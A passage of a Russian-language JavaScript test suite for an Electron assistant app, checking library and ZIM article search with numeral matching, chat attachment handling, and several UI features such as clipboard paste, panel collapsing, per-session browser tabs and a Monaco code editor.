      + '\n\n' + 'Повтор фразы. '.repeat(80)
      + '\n\nЗаповедь тринадцатая снова здесь. ' + 'Хвост. '.repeat(100);
    await lib.add('Книга.txt', Buffer.from(long, 'utf8'));
    await lib.add('Другая.md', Buffer.from('# Другая\n\nЗдесь написано: Заповедь 13 и просто 13 принципов.', 'utf8'));
    const entry = lib.findEntry('Книга.txt');
    // точный поиск (регистронезависимо / регистрозависимо)
    const ex = lib.search('заповедь тринадцатая: держись', 5, 0.03, { source: 'text', exact: true });
    assert.ok(ex.length >= 1 && ex.length <= 2, 'фраза в зоне перекрытия чанков может дать 1–2 фрагмента');
    assert.equal(ex[0].file, 'Книга.txt');
    assert.ok(ex[0].snippet.includes('держиcь') || ex[0].snippet.includes('держись'));
    assert.equal(lib.search('ЗАПОВЕДЬ ТРИНАДЦАТАЯ: ДЕРЖИСЬ', 5, 0.03, { source: 'text', exact: true, caseSensitive: true }).length, 0);
    // регулярное выражение
    const re = lib.search('Заповедь\\s+(13|[а-яё]+)', 5, 0.03, { source: 'text', regex: true });
    assert.ok(re.length >= 2);
    assert.ok(re.some((r) => r.file === 'Книга.txt') && re.some((r) => r.file === 'Другая.md'));
    assert.throws(() => lib.search('(', 5, 0.03, { source: 'text', regex: true }), /регулярное выражение/);
    // фильтры file / title
    const one = lib.search('Заповедь', 5, 0.0, { source: 'text', file: 'Другая' });
    assert.ok(one.length >= 1 && one.every((r) => r.file === 'Другая.md'));
    const tf = lib.search('Заповедь', 5, 0.0, { source: 'text', title: 'Другая' });
    assert.ok(tf.length >= 1 && tf.every((r) => r.file === 'Другая.md'));
    // числительные: 13 / XIII находят «тринадцатая» и наоборот
    const n13 = lib.search('13', 5, 0.01, { source: 'text' });
    assert.ok(n13.some((r) => r.file === 'Книга.txt'), 'запрос 13 должен находить «тринадцатая»');
    const nRoman = lib.search('XIII', 5, 0.01, { source: 'text' });
    assert.ok(nRoman.some((r) => r.file === 'Книга.txt'));
    const nWord = lib.search('тринадцатая', 5, 0.01, { source: 'text' });
    assert.ok(nWord.some((r) => r.file === 'Другая.md'), 'запрос «тринадцатая» должен находить «13»');
    // несколько сниппетов вокруг разных совпадений
    const multi = 'Начало. ' + 'Заполнитель. '.repeat(70) + 'Первое совпадение: заповедь тринадцатая тут. ' + 'Заполнитель. '.repeat(70) + 'Второе совпадение: заповедь тринадцатая вот здесь. ' + 'Конец.';
    const sn = searchUtils.bestSnippets(multi, 'заповедь тринадцатая', { max: 2 });
    assert.equal(sn.length, 2);
    assert.ok(sn[0].includes('Первое совпадение') && sn[1].includes('Второе совпадение'));
    // TOC документа и кэш фрагментов
    const toc = lib.toc({ file: 'Книга.txt', limit: 10 });
    assert.ok(toc.total >= 2 && toc.items[0].part === 1);
    const tocQ = lib.toc({ file: 'Книга.txt', query: 'Заповедь тринадцатая' });
    assert.ok(tocQ.items.length >= 1);
    const parts = lib.getEntryChunks(entry);
    assert.ok(parts.length >= 2);
    assert.ok(lib.chunksByEntry.has(entry.id));
    const rp = await lib.readPart('Книга.txt', 1);
    assert.equal(rp.total, parts.length);
    assert.ok(rp.text.length > 100);
    // покрытие неполного (обрезанного) файла
    const cov = lib.entryCoverage({ id: 'x', name: 'big.txt', ext: 'txt', enabled: true, chars: 4000000, chunks: 10, truncated: true });
    assert.equal(cov.partial, true);
    assert.match(cov.note, /неполный/);
    const det = lib.searchDetailed('абракадабра', 5, 0.03, { source: 'text' });
    assert.equal(det.results.length, 0);
    assert.ok(det.coverage.length >= 1 && det.warnings.length === 0);
    // вывод инструментов
    const ctx = { library: lib };
    const out = await byName.library_search.execute({ query: 'Заповедь тринадцатая', exact: true, source: 'text', k: 2 }, ctx);
    assert.ok(out.includes('Покрытие индекса') && out.includes('совпало'));
    const outToc = await byName.library_toc.execute({ file: 'Книга.txt' }, ctx);
    assert.ok(outToc.includes('оглавление'));
    const outRead = await byName.library_read.execute({ file: 'Книга.txt', part: 1 }, ctx);
    assert.ok(outRead.includes('фрагмент 1/'));
  } finally { fs.rmSync(dir, { recursive: true, force: true }); }
});

test('zim-reader: поиск статей — числительные, AND→OR, exact/regex, сниппеты и бюджет', () => {
  const { ZimArchive } = require('../src/zim-reader');
  const z = new ZimArchive(path.join(os.tmpdir(), 'fake-search.zim'));
  z.indexLoaded = true;
  const mk = (ordinal, title, url) => ({ path: `C/${url}`, title, url, ns: 'C', mime: 'text/html', ordinal });
  z.articles = [
    mk(1, 'Заповедь тринадцатая', 'Заповедь_тринадцатая'),
    mk(2, 'Заповедь первая', 'Заповедь_первая'),
    mk(3, '1С:ERP Управление предприятием 2.0', '1С:ERP'),
    mk(4, 'Авторы', 'Авторы'),
    mk(5, 'Другая статья', 'Другая_статья'),
  ];
  z._plainText = (a) => {
    if (a.path === 'C/Другая_статья') return 'В этом тексте сказано: нужно совершить выкуп сына и укрепить его связь с жизнью. Ещё немного слов.';
    if (a.path === 'C/Заповедь_тринадцатая') return 'Заповедь тринадцатая: совершить выкуп сына.';
    return 'Обычный текст статьи без нужных слов.';
  };
  // AND по заголовкам и числительные
  const r1 = z.searchArticlesDetailed('Заповедь 13', { limit: 5, timeBudgetMs: 0, titlesOnly: true });
  assert.equal(r1.matchedBy, 'all');
  assert.equal(r1.items[0].title, 'Заповедь тринадцатая');
  assert.ok(r1.items[0].matched.includes('13'));
  assert.equal(r1.scanned, 0);
  const rRoman = z.searchArticlesDetailed('Заповедь XIII', { limit: 5, timeBudgetMs: 0, titlesOnly: true });
  assert.equal(rRoman.items[0].title, 'Заповедь тринадцатая');
  // AND не дал результата → OR с покрытием, без ложного «торы» → «Авторы»
  const r2 = z.searchArticlesDetailed('Заповеди Торы тринадцатая', { limit: 5, timeBudgetMs: 0 });
  assert.equal(r2.matchedBy, 'partial');
  assert.equal(r2.items[0].title, 'Заповедь тринадцатая');
  assert.ok(!r2.items.some((x) => x.title === 'Авторы'));
  // exact и regex
  const r3 = z.searchArticlesDetailed('Заповедь тринадцатая', { limit: 5, timeBudgetMs: 0, exact: true });
  assert.equal(r3.matchedBy, 'exact');
  assert.equal(r3.items.length, 1);
  const r4 = z.searchArticlesDetailed('Заповедь (первая|тринадцатая)', { limit: 5, timeBudgetMs: 0, regex: true });
  assert.equal(r4.matchedBy, 'regex');
  assert.equal(r4.items.length, 2);
  assert.throws(() => z.searchArticlesDetailed('[', { limit: 5, timeBudgetMs: 0, regex: true }), /регулярное выражение/);
  // полнотекстовый добор с несколькими сниппетами
  const r5 = z.searchArticlesDetailed('выкуп сына', { limit: 5, timeBudgetMs: 1000 });
  assert.equal(r5.items[0].title, 'Другая статья');
  assert.equal(r5.items[0].titleMatch, false);
  assert.ok(r5.items[0].matched.includes('выкуп') && r5.items[0].matched.includes('сына'));
  assert.ok(r5.items[0].snippet.includes('выкуп сына'));
  assert.ok(r5.items[0].snippets.length >= 1);
  assert.equal(r5.truncatedByBudget, false);
  // бюджет: при нехватке времени проход останавливается и сообщает об этом
  const z2 = new ZimArchive(path.join(os.tmpdir(), 'fake-search2.zim'));
  z2.indexLoaded = true;
  z2.articles = Array.from({ length: 80 }, (_, i) => mk(i + 1, `Статья ${i}`, `A${i}`));
  z2._plainText = () => { const t = Date.now(); while (Date.now() - t < 1) { /* имитация тяжёлой распаковки */ } return 'Здесь есть выкуп сына.'; };
  const rb = z2.searchArticlesDetailed('выкуп сына', { limit: 5, timeBudgetMs: 1 });
  assert.equal(rb.truncatedByBudget, true);
  assert.ok(rb.scanned >= 5 && rb.scanned < 80, 'проход должен остановиться по бюджету, не доходя до конца');
  // список статей по запросу (UI /api/zim/list) тоже понимает числа и OR
  const list = z.listArticles({ q: 'Заповедь 13', limit: 10 });
  assert.equal(list.items[0].title, 'Заповедь тринадцатая');
});

test('numbers/search-utils: числительные 13↔тринадцатая↔XIII, стемминг, покрытие запроса и нормализация', () => {
  const { canonicalNumber, simpleStem } = require('../src/numbers');
  const su = require('../src/search-utils');
  for (const w of ['13', 'тринадцать', 'тринадцатая', 'тринадцатой', 'XIII', 'xiii']) {
    assert.equal(canonicalNumber(w), 13, `ожидалось число 13 для «${w}»`);
  }
  assert.equal(canonicalNumber('первая'), 1);
  assert.equal(canonicalNumber('21'), 21);
  assert.equal(canonicalNumber('слово'), null);
  assert.equal(canonicalNumber('авторы'), null);
  assert.equal(canonicalNumber(''), null);
  // стемминг убирает окончания, но не портит короткие слова и основы
  assert.equal(simpleStem('заповеди'), simpleStem('заповедь'));
  assert.equal(su.matchQuery('тринадцатая заповедь', su.parseQuery('тринадцать')).all, true);
  assert.notEqual(simpleStem('торы'), simpleStem('авторы'));
  assert.equal(simpleStem('ум'), 'ум');
  // разбор запроса: стоп-слова отбрасываются, дубли схлопываются, числительные дают num
  const pq = su.parseQuery('Заповеди и Торы 13 заповеди');
  assert.deepEqual(pq.terms.map((t) => t.raw), ['заповеди', 'торы', '13']);
  assert.equal(pq.terms.find((t) => t.raw === '13').num, 13);
  assert.equal(su.parseQuery('и').terms.length, 1, 'запрос из одних стоп-слов не должен быть пустым');
  // matchQuery: AND/покрытие/фраза/ложные срабатывания
  const full = su.matchQuery('Заповедь тринадцатая: держись пути', su.parseQuery('Заповеди 13'));
  assert.equal(full.all, true);
  assert.equal(full.matchedCount, 2);
  assert.deepEqual(full.matched, ['заповеди', '13']);
  assert.equal(full.phrase, false);
  const orPartial = su.matchQuery('Заповедь тринадцатая: держись пути', pq);
  assert.equal(orPartial.all, false);
  assert.equal(orPartial.matchedCount, 2);
  assert.ok(Math.abs(orPartial.coverage - 2 / 3) < 1e-9);
  const partial = su.matchQuery('Тринадцатая заповедь', su.parseQuery('Заповеди Торы тринадцатая'));
  assert.equal(partial.all, false);
  assert.equal(partial.matchedCount, 2);
  assert.ok(Math.abs(partial.coverage - 2 / 3) < 1e-9);
  assert.equal(su.matchQuery('Авторы', su.parseQuery('торы')).matchedCount, 0);
  assert.equal(su.matchQuery('Заповедь тринадцатая', su.parseQuery('заповедь 13')).phrase, false);
  assert.equal(su.matchQuery('Это заповедь тринадцатая здесь', su.parseQuery('заповедь тринадцатая')).phrase, true);
  // нормализация ё→е и пробелов
  assert.equal(su.normText('  Ёлка   и\tТринадцатая \n'), 'елка и тринадцатая');
  assert.deepEqual(su.wordsOf('Ёжик, 13-й!'), ['ежик', '13', 'й']);
  // сниппеты: несколько окон вокруг лучших мест
  const long = 'Начало. ' + 'Заполнитель. '.repeat(80) + 'тут заповедь тринадцатая. ' + 'Заполнитель. '.repeat(80) + 'а вот ещё заповедь тринадцатая. ' + 'Конец.';
  const sn = su.bestSnippets(long, 'заповедь тринадцатая', { max: 2 });
  assert.equal(sn.length, 2);
  assert.equal(su.snippetText(sn), sn.join('\n…\n'));
});

test('chat-attachments: описания вложений в метаданных и блоках для LLM', () => {
  const { normalizeChatAttachments, buildAttachmentBlocks } = require('../src/chat-attachments');
  const items = normalizeChatAttachments([
    { name: 'clipboard.png', path: 'data/attachments/a.png', size: 1024, description: '  Что на картинке?  ' },
    { name: 'doc.txt', path: 'data/attachments/b.txt', size: 12, text: 'привет', caption: 'прочитай' },
    { name: 'old.pdf', path: 'data/attachments/c.pdf', desc: 'договор', size: '55' },
    { name: '', path: 'data/attachments/x' }, // без имени отбрасывается
  ]);
  assert.equal(items.length, 3);
  assert.equal(items[0].description, 'Что на картинке?');
  assert.equal(items[1].description, 'прочитай');
  assert.equal(items[2].description, 'договор');
  assert.equal(items[2].size, 55);
  // лимит 5 и обрезка описания
  const many = normalizeChatAttachments(Array.from({ length: 8 }, (_, i) => ({ name: `f${i}.png`, description: 'x'.repeat(1200) })));
  assert.equal(many.length, 5);
  assert.equal(many[0].description.length, 1000);
  // блоки: описание вставляется и для картинки, и для текста/файла
  const blocks = buildAttachmentBlocks([
    { name: 'clipboard.png', path: 'data/attachments/a.png', size: 2048, description: 'Что на картинке?' },
    { name: 'doc.txt', path: 'data/attachments/b.txt', size: 12, text: 'привет', description: 'прочитай' },
    { name: 'archive.zip', path: 'data/attachments/c.zip', size: 99, description: '' },
  ], { fmtSize: (n) => (n / 1024).toFixed(1) + ' КБ', imgMimeByExt: { png: 'image/png' } });
  assert.equal(blocks.length, 3);
  assert.match(blocks[0], /\[Вложение 1: clipboard\.png — 2\.0 КБ, путь: data\/attachments\/a\.png\]/);
  assert.ok(blocks[0].includes('Описание вложения от пользователя: Что на картинке?'));
  assert.ok(blocks[0].includes('Это изображение'));
  assert.ok(blocks[1].includes('Описание вложения от пользователя: прочитай') && blocks[1].includes('Содержимое файла') && blocks[1].includes('привет'));
  assert.ok(blocks[2].includes('прочитай файл через read_file'));
  assert.ok(!blocks[2].includes('Описание вложения от пользователя'));
  // Hermes-вариант: свои подсказки
  const h = buildAttachmentBlocks([
    { name: 'clipboard.png', path: 'p', size: 1, description: 'смотри' },
    { name: 'a.zip', path: 'p', size: 1 },
  ], { fmtSize: () => '1 Б', imgMimeByExt: { png: 'image/png' }, hermes: true });
  assert.ok(h[0].includes('Описание вложения от пользователя: смотри') && h[0].includes('прикреплено к сообщению.'));
  assert.ok(h[1].includes('можно прочитать инструментами.'));
  // сервер использует общий модуль в обоих обработчиках чата
  const srv = fs.readFileSync(path.join(ROOT, 'server.js'), 'utf8');
  assert.equal((srv.match(/normalizeChatAttachments\(body\.attachments/g) || []).length, 2);
  assert.equal((srv.match(/buildAttachmentBlocks\(attachments/g) || []).length, 2);
  assert.ok(srv.includes("require('./src/chat-attachments')"));
});

test('ui: вставка картинки/файла из буфера обмена, drag&drop и описание вложения в чате', () => {
  const app = fs.readFileSync(path.join(ROOT, 'public', 'app.js'), 'utf8');
  const html = fs.readFileSync(path.join(ROOT, 'public', 'index.html'), 'utf8');
  const css = fs.readFileSync(path.join(ROOT, 'public', 'style.css'), 'utf8');
  const main = fs.readFileSync(path.join(ROOT, 'electron', 'main.js'), 'utf8');
  const preload = fs.readFileSync(path.join(ROOT, 'electron', 'preload.js'), 'utf8');
  const clip = fs.readFileSync(path.join(ROOT, 'electron', 'clipboard-files.js'), 'utf8');
  // Electron: чтение системного буфера (картинка image/png и скопированные файлы text/uri-list) через IPC
  assert.ok(preload.includes('readClipboardFiles') && preload.includes("ipcRenderer.invoke('ferst:readClipboardFiles')"));
  assert.ok(main.includes("ipcMain.handle('ferst:readClipboardFiles'") && main.includes('readClipboardFiles(clipboard)'));
  assert.ok(clip.includes('clipboard.read()') && clip.includes('text/uri-list') && clip.includes("'image/png'") && clip.includes('fileURLToPath'));
  assert.ok(clip.includes('CLIPBOARD_MAX_BYTES = 10 * 1024 * 1024'));
  const cf = require('../electron/clipboard-files');
  assert.equal(cf.clipboardPathsFromText('file:///C:/tmp/a%20b.png\r\n# comment\r\nfile:///C:/tmp/c.txt').length, 2);
  assert.equal(cf.clipboardPathsFromText('https://example.com/a.png').length, 0);
  // UI: Ctrl+V на документе → handlePaste; синхронные файлы + нативный буфер Electron
  assert.ok(app.includes("document.addEventListener('paste'") && app.includes('async function handlePaste(e)'));
  assert.ok(app.includes('clipboardEventFiles(e)') && app.includes('attachFromNativeClipboard()'));
  assert.ok(app.includes('async function pickFiles(fileList, source = ') && app.includes("pickFiles(files, 'clipboard')"));
  assert.ok(app.includes('function normalizeAttachmentFile') && app.includes("function attachmentStamp()") && app.includes('new File([arr]'));
  // любые файлы: drag&drop на чат + скрепка по-прежнему без ограничения типов
  assert.ok(app.includes('function initFileDropTargets()') && app.includes("pickFiles(files, 'drop')") && app.includes('initFileDropTargets();'));
  assert.ok(html.includes('id="fileDropHint"') && html.includes('прикрепить файлы к сообщению'));
  assert.ok(html.includes('вставить из буфера обмена (Ctrl+V)'));
  assert.ok(css.includes('.main.file-drop-active .composer-inner') && css.includes('.main.file-drop-active .chat'));
  assert.ok(!/id="fileInput"[^>]*accept=/.test(html), 'скрепка должна принимать любой файл');
  // описание вложения: поле в трее, передача description на сервер и показ в сообщении/истории
  assert.ok(app.includes("desc.placeholder = 'Описание вложения (необязательно)'"));
  assert.ok(app.includes('if (desc) meta.description = desc;'));
  assert.ok(app.includes('const descs = attachments'));
  assert.ok(app.includes("drow.className = 'attach-descs'"));
  assert.ok(css.includes('.attach-item') && css.includes('.attach-desc') && css.includes('.attach-desc-view'));
  // Enter в поле описания отправляет сообщение
  assert.ok(app.includes("desc.addEventListener('keydown'") && app.includes("submitComposer('')"));
});

test('ui: панель «План дел» по центру и сворачивается', () => {
  const app = fs.readFileSync(path.join(ROOT, 'public', 'app.js'), 'utf8');
  const css = fs.readFileSync(path.join(ROOT, 'public', 'style.css'), 'utf8');
  // центрирование в обычном и dock-режиме (раньше body.dock .todo-bar прижимал панель к левому краю)
  assert.ok(/\.todo-bar\s*\{[^}]*max-width:\s*820px[^}]*margin:\s*0 auto/.test(css));
  assert.ok(/body\.dock \.todo-bar\s*\{[^}]*margin:\s*0 auto/.test(css));
  assert.ok(!/body\.dock \.todo-bar\s*\{[^}]*margin:\s*0 4px/.test(css));
  assert.ok(/body\.dock \.goal-bar, body\.dock \.plan-bar\s*\{[^}]*margin:\s*0 auto/.test(css));
  // кнопка сворачивания и запоминание состояния
  assert.ok(app.includes("toggle.className = 'todo-toggle'"));
  assert.ok(app.includes("icon('chevron', 13, 2.2)"));
  assert.ok(app.includes("'ferst.todoCollapsed.v1'"));
  assert.ok(app.includes('Свернуть план дел') && app.includes('Развернуть план дел'));
  assert.ok(app.includes("bar.classList.toggle('collapsed', next)"));
  assert.ok(css.includes('.todo-toggle') && css.includes('.todo-bar.collapsed .todo-items { display: none; }'));
  assert.ok(css.includes('.todo-bar.collapsed .todo-toggle svg { transform: rotate(-90deg); }'));
});

test('ui: панель браузера сворачивается без остановки страниц и возвращается кнопкой «Браузер»', () => {
  const app = fs.readFileSync(path.join(ROOT, 'public', 'app.js'), 'utf8');
  const css = fs.readFileSync(path.join(ROOT, 'public', 'style.css'), 'utf8');
  const html = fs.readFileSync(path.join(ROOT, 'public', 'index.html'), 'utf8');
  // кнопка «Свернуть» рядом с «Закрыть» в шапке панели браузера
  assert.ok(html.includes('id="btnBrowserMinimize"') && html.includes('id="btnBrowserClose"'));
  assert.ok(html.indexOf('id="btnBrowserMinimize"') < html.indexOf('id="btnBrowserClose"'));
  assert.ok(html.includes('title="Свернуть панель (страницы продолжат работать)"'));
  // сворачивание не удаляет вкладки/frame: панель уводится за экран, webview не тронут
  assert.ok(app.includes('let browserMinimized = false;') && app.includes('function minimizeBrowserPanel()') && app.includes('function restoreBrowserPanel()'));
  assert.ok(app.includes("dock.classList.add('minimized')") && app.includes("document.body.classList.add('browser-minimized')"));
  assert.ok(app.includes("frame.setAttribute('webpreferences', 'backgroundThrottling=no')"));
  assert.ok(app.includes("$('#btnBrowserMinimize')?.addEventListener('click', minimizeBrowserPanel)"));
  // кнопка браузера сворачивает/возвращает панель (а не закрывает вкладки)
  assert.ok(/function browserTogglePanel\(\)[\s\S]{0,1100}browserMinimized[\s\S]{0,300}restoreBrowserPanel\(\)[\s\S]{0,300}minimizeBrowserPanel\(\)/.test(app));
  assert.ok(app.includes("else if (act === 'browser') browserTogglePanel();"));
  // в свёрнутом состоянии панель скрыта, но не через display:none (страницы и музыка продолжают работать)
  assert.ok(/body\.browser-minimized \.browser-dock\.open\s*\{[^}]*left:\s*-20000px\s*!important[^}]*opacity:\s*0\s*!important[^}]*pointer-events:\s*none\s*!important/.test(css));
  assert.ok(!/body\.browser-minimized \.browser-dock\.open\s*\{[^}]*display:\s*none/.test(css));
  // полное закрытие очищает состояние сворачивания
  const closeFn = app.slice(app.indexOf('function closeBrowserPanel()'), app.indexOf('function closeBrowserPanel()') + 2600);
  assert.ok(closeFn.includes('browserMinimized = false') && closeFn.includes("classList.remove('open', 'minimized')") && closeFn.includes("classList.remove('browser-minimized')"));
});

test('ui: у каждой сессии чата свои вкладки и своё состояние открытости браузера', () => {
  const app = fs.readFileSync(path.join(ROOT, 'public', 'app.js'), 'utf8');
  const css = fs.readFileSync(path.join(ROOT, 'public', 'style.css'), 'utf8');
  // хранилище сессий браузера и ключ сессии (черновик нового чата — отдельный 'new')
  assert.ok(app.includes("const BROWSER_STORAGE_KEY = 'ferst.browserSessions.v1';"));
  assert.ok(app.includes("const BROWSER_NEW_SESSION_KEY = 'new';"));
  assert.ok(/function browserKeyForSession\(sessionId\) \{\s*return sessionId \? 's:' \+ String\(sessionId\) : BROWSER_NEW_SESSION_KEY;/.test(app));
  assert.ok(app.includes('function serializeBrowserBucket(bucket)') && app.includes('function hydrateBrowserBucket(bucket)'));
  assert.ok(app.includes('function restorePersistedBrowserSessions()') && app.includes('localStorage.getItem(BROWSER_STORAGE_KEY)'));
  assert.ok(app.includes('function persistCurrentBrowserSession()') && app.includes('localStorage.setItem(BROWSER_STORAGE_KEY, JSON.stringify(out))'));
  // переключение сессии: сохраняет старую, скрывает её frame, поднимает состояние новой; вкладки старой не уничтожаются
  const swStart = app.indexOf('function switchBrowserSession(key)');
  assert.ok(swStart >= 0);
  const swEnd = app.indexOf('function promoteBrowserSession', swStart);
  const swFn = app.slice(swStart, swEnd > swStart ? swEnd : swStart + 5200);
  assert.ok(swFn.includes('saveCurrentBrowserSessionState()') && swFn.includes('hydrateBrowserBucket(bucket)'));
  assert.ok(swFn.includes('oldVisible') && swFn.includes('newVisible') && swFn.includes("window.ferstAPI.expandBrowser(newVisible)"));
  assert.ok(swFn.includes('session-hidden') && swFn.includes("document.body.classList.remove('browser-minimized', 'dock-browser', 'browser-max')"));
  assert.ok(!swFn.includes('closeBrowserPanel()'), 'переключение сессии не должно закрывать/уничтожать вкладки старой сессии');
  assert.ok(css.includes('.browser-frame.session-hidden { visibility: hidden !important;'), 'frame неактивной сессии скрывается, но остаётся живым');
  // открытие сессии и новый чат переключают браузерное состояние; первое сообщение переносит черновик в сессию
  const openStart = app.indexOf('async function openSession(id)');
  assert.ok(openStart >= 0 && app.slice(openStart, openStart + 5000).includes('switchBrowserSession(browserKeyForSession(id))'));
  const newStart = app.indexOf('function newChat()');
  assert.ok(newStart >= 0 && app.slice(newStart, newStart + 2000).includes('resetBrowserSessionForNewChat()'));
  assert.ok(app.includes('if (!prevSessionId) promoteBrowserSession(ev.sessionId);'));
  assert.ok(app.includes('discardBrowserSession(s.id)'));
  // удаление сессии освобождает её вкладки; закрытие панели в одной сессии не трогает другие bucket'ы
  const discardFn = app.slice(app.indexOf('function discardBrowserBucket(key)'), app.indexOf('function discardBrowserBucket(key)') + 900);
  assert.ok(discardFn.includes('releaseBrowserTabResources(tab)') && discardFn.includes('browserSessionBuckets.delete(key)'));
  assert.ok(app.includes('bucket.open = false;') && app.includes("const newMax = !!(bucket.open && !bucket.minimized && bucket.max);"));
});

test('ui: встроенный редактор кода Monaco — кнопка в браузере, подсветка, подсказки, диагностика и сохранение', () => {
  const app = fs.readFileSync(path.join(ROOT, 'public', 'app.js'), 'utf8');
  const html = fs.readFileSync(path.join(ROOT, 'public', 'index.html'), 'utf8');
  const css = fs.readFileSync(path.join(ROOT, 'public', 'style.css'), 'utf8');
  const srv = fs.readFileSync(path.join(ROOT, 'server.js'), 'utf8');
  // Полная сборка Monaco 0.45 (ядро VS Code) лежит локально и отдаётся статикой /static/
  const vs = path.join(ROOT, 'public', 'notes-app', 'static', 'monaco', 'min', 'vs');
  for (const rel of ['loader.js', 'editor/editor.main.js', 'editor/editor.main.css', 'base/worker/workerMain.js',
    'language/typescript/tsWorker.js', 'language/css/cssWorker.js', 'language/html/htmlWorker.js', 'language/json/jsonWorker.js',
    'basic-languages/python/python.js', 'basic-languages/rust/rust.js', 'basic-languages/markdown/markdown.js']) {
    assert.ok(fs.existsSync(path.join(vs, rel)), 'нет файла Monaco: ' + rel);
  }
  // Кнопка рядом с книгами/заметками и панель редактора в браузере
  assert.ok(html.includes('id="btnBrowserCode"'));
  const iBooks = html.indexOf('id="btnBrowserBooks"'), iCode = html.indexOf('id="btnBrowserCode"');
  assert.ok(iBooks > 0 && iCode > iBooks && iCode < html.indexOf('id="btnBrowserNewTab"'), 'кнопка редактора кода должна быть рядом с книгами');
  for (const id of ['browserCode', 'codeEditor', 'codeDiffEditor', 'codeOverlay', 'codeQuickOpen', 'codeQuickInput', 'codeQuickList', 'btnCodeSave', 'btnCodeReload', 'btnCodeFormat', 'btnCodeFind', 'btnCodeOutline', 'btnCodeQuick', 'btnCodeDiff', 'btnCodePalette', 'codeLang', 'codePos', 'codeDiag', 'codeState']) {
    assert.ok(html.includes(`id="${id}"`), 'нет элемента редактора: ' + id);
  }
  // Ленивая загрузка Monaco, worker'ы, тема, сниппеты и полноценные команды редактора
  assert.ok(app.includes("const CODE_MONACO_BASE = '/static/monaco/min/';"));
  assert.ok(app.includes('function ensureMonaco()') && app.includes('window.MonacoEnvironment =') && app.includes('getWorker:') && app.includes('workerMain.js'));
  assert.ok(app.includes('function registerMonacoSnippets(monaco)') && app.includes('registerCompletionItemProvider(lang'));
  assert.ok(app.includes('function ensureCodeEditor()') && app.includes('quickSuggestions:') && app.includes('bracketPairColorization:') && app.includes('wordBasedSuggestions:'));
  assert.ok(app.includes("codeEditor.addAction({") && app.includes("id: 'ferst.code.save'") && app.includes('monaco.KeyMod.CtrlCmd | monaco.KeyCode.KeyS'));
  assert.ok(app.includes('onDidChangeMarkers') && app.includes('getModelMarkers') && app.includes('MarkerSeverity.Error'));
  assert.ok(app.includes('editor.action.formatDocument') && app.includes("'actions.find'") && app.includes("'editor.action.quickCommand'"));
  assert.ok(app.includes("'/api/editor/read?path='") && app.includes("fetch('/api/editor/save'"));
  // Доп. функции: быстрое открытие файла (Ctrl+P), Diff с сохранённым, символы, хлебные крошки, зум колесом
  assert.ok(app.includes('function openCodeQuickOpen()') && app.includes('function codeQuickScore(query, rel)') && app.includes("'/api/editor/files'"));
  assert.ok(app.includes("id: 'ferst.code.quickOpen'") && app.includes("$('#btnCodeQuick')?.addEventListener('click', openCodeQuickOpen)"));
  assert.ok(app.includes('function toggleCodeDiff()') && app.includes('createDiffEditor(host') && app.includes("id: 'ferst.code.diff'") && app.includes("$('#btnCodeDiff')?.addEventListener('click', toggleCodeDiff)"));
  assert.ok(app.includes('function outlineActiveCodeTab()') && app.includes("'editor.action.quickOutline'"));
  assert.ok(app.includes('breadcrumbs: { enabled: true') && app.includes('mouseWheelZoom: true') && app.includes('occurrencesHighlight: true'));
  // Файлы кода/текста открываются в Monaco; HTML-страницы по умолчанию — в браузере (редактор доступен переключателем)
  assert.ok(app.includes('function isCodeEditorFile(pathStr)') && app.includes('function browserFileKind(pathStr)') && app.includes('function isHtmlPreviewFile(pathStr)'));
  assert.ok(/function browserFileKind\(pathStr\) \{[\s\S]{0,400}?if \(isHtmlPreviewFile\(pathStr\)\) return 'frame';[\s\S]{0,120}?return isCodeEditorFile\(pathStr\) \? 'code' : 'frame';/.test(app));
  assert.ok(app.includes("'ts', 'tsx', 'json'") && app.includes('function codeLanguageForFile(pathStr)'));
  assert.ok(/ts:\s*'typescript',\s*tsx:\s*'typescript'/.test(app) && app.includes('py:') && app.includes('function codeLanguageForFile(pathStr)'));
  assert.ok(app.includes("if (showCode) { tab.codeWantFocus = !opts.noFocus; showCodeTab(tab"));
  assert.ok(app.includes("case 'meta'") && app.includes("function openCodeEditorPanel()") && app.includes("$('#btnBrowserCode')?.addEventListener('click', openCodeEditorPanel)"));
  assert.ok(app.includes("'py', 'pyw', 'java'") && app.includes('LOCAL_FILE_EXTS'));
  // Сервер: безопасное чтение/запись в рабочей папке
  assert.ok(srv.includes('function resolveEditorFile(rel, wsRaw = null)') && srv.includes('const EDITOR_MAX_BYTES = 5 * 1024 * 1024;'));
  assert.ok(srv.includes("pathname === '/api/editor/read'") && srv.includes("pathname === '/api/editor/save'") && srv.includes('resolveEditorFile(rel, body.ws || null)'));
  assert.ok(srv.includes('async function listEditorFiles(root)') && srv.includes("pathname === '/api/editor/files'") && srv.includes('const EDITOR_LIST_MAX_FILES = 5000;'));
  assert.ok(css.includes('.browser-code {') && css.includes('#codeEditor {') && css.includes('.code-status-diag.err') && css.includes('.browser-body.tree-open .browser-code'));
  assert.ok(css.includes('#codeDiffEditor.open') && css.includes('.code-quick {') && css.includes('.code-quick-item.active'));
});

test('ui: в списке сессий виден индикатор сессии, в которой работает агент', () => {
  const app = fs.readFileSync(path.join(ROOT, 'public', 'app.js'), 'utf8');
  const css = fs.readFileSync(path.join(ROOT, 'public', 'style.css'), 'utf8');
  const srv = fs.readFileSync(path.join(ROOT, 'server.js'), 'utf8');
  assert.ok(app.includes('function isSessionWorking(s)') && app.includes('function sessionWorkingChipHtml()') && app.includes('function updateSessionWorkingIndicators()'));
  assert.ok(app.includes('const isWorking = isSessionWorking(s);') && app.includes("div.className = 'session-item' + (s.id === state.sessionId ? ' active' : '') + (isWorking ? ' working' : '')"));
  assert.ok(app.includes('session-working-ring') && app.includes('session-working-label') && app.includes('Агент работает в этой сессии'));
  assert.ok(app.includes('updateSessionWorkingIndicators();') && app.includes('if (!prevSessionId && ev.sessionId)'));
  assert.ok(srv.includes('running: activeSessions.has(s.id)') && srv.includes('saveSession(session); } catch { /* не критично */ }'));
  assert.ok(css.includes('.session-item.working {') && css.includes('.session-working {') && css.includes('.session-working-ring {') && css.includes('@keyframes sessionWorkSpin'));
  assert.ok(css.includes('@keyframes sessionWorkGlow') && css.includes('.session-working-label'));
});

test('ui: поля ввода чата не получают фокус автоматически (старт, окно, ответ, новый чат, вложения)', () => {
  const app = fs.readFileSync(path.join(ROOT, 'public', 'app.js'), 'utf8');
  // Никаких программных inputEl.focus()/ensureComposerUsable(true) в чате
  assert.ok(!app.includes('inputEl.focus'), 'не должно быть принудительного фокуса поля ввода чата');
  assert.ok(!/ensureComposerUsable\(true/.test(app));
  const guards = app.slice(app.indexOf('function initComposerGuards()'), app.indexOf('/* ---------- Иконки'));
